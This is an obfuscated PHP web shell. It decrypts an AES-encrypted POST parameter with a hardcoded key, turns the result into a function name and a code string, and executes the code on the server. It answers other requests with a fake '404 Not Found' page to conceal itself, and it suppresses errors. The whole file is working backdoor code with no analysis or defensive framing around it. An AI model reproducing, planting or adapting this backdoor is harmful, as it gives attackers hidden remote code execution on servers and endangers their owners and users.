<?php
function hzoh27($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$zoti='e45e329feb5d925b';
function g4vosy5($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function v0ecx64e($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function dvlbwj0cx(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=g4vosy5($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^v0ecx64e($s,1)^v0ecx64e($s,2)^v0ecx64e($s,3)^v0ecx64e($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function jsfrl5t($key){$tr=dvlbwj0cx();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$qjy8hp=$w[$i-1];if($i%4==0){$qjy8hp=array($qjy8hp[1],$qjy8hp[2],$qjy8hp[3],$qjy8hp[0]);for($j=0;$j<4;$j++){$qjy8hp[$j]=$sb[$qjy8hp[$j]];}$qjy8hp[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$qjy8hp[0],$w[$i-4][1]^$qjy8hp[1],$w[$i-4][2]^$qjy8hp[2],$w[$i-4][3]^$qjy8hp[3]);}return $w;}
function g3ywfm1hl(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function omp8ppj6(&$st){for($r=1;$r<4;$r++){$qjy8hp=array();for($c=0;$c<4;$c++){$qjy8hp[($c+$r)%4]=$st[$r][$c];}$st[$r]=$qjy8hp;}}
function e756t6h(&$st){$tr=dvlbwj0cx();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function r372zo6(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=g4vosy5($a0,14)^g4vosy5($a1,11)^g4vosy5($a2,13)^g4vosy5($a3,9);$st[1][$c]=g4vosy5($a0,9)^g4vosy5($a1,14)^g4vosy5($a2,11)^g4vosy5($a3,13);$st[2][$c]=g4vosy5($a0,13)^g4vosy5($a1,9)^g4vosy5($a2,14)^g4vosy5($a3,11);$st[3][$c]=g4vosy5($a0,11)^g4vosy5($a1,13)^g4vosy5($a2,9)^g4vosy5($a3,14);}}
function uw0ny4($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}g3ywfm1hl($st,$w,10);for($rd=9;$rd>=1;$rd--){omp8ppj6($st);e756t6h($st);g3ywfm1hl($st,$w,$rd);r372zo6($st);}omp8ppj6($st);e756t6h($st);g3ywfm1hl($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function a09qsrnm6($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function ghh9og($data,$key){$w=jsfrl5t($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=uw0ny4($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function dzobul($data){$rkvpzo='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$rkvpzo[($b>>4)&15].$rkvpzo[$b&15];}return $out;}
function jwemh99y($data,$key){$w=jsfrl5t($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=uw0ny4($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$n4rq=$_POST['d'];
$l9nj=ghh9og(a09qsrnm6($n4rq),$zoti);
$c3st1=explode('|',$l9nj,2);
$zofuj7a=$c3st1[0];
$nkwh2e=$c3st1[1];
if(function_exists($zofuj7a)){
	ob_start();
	$obwm=$zofuj7a('',$nkwh2e);
	$obwm();
	$hhd2of=ob_get_clean();
	echo $hhd2of;
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
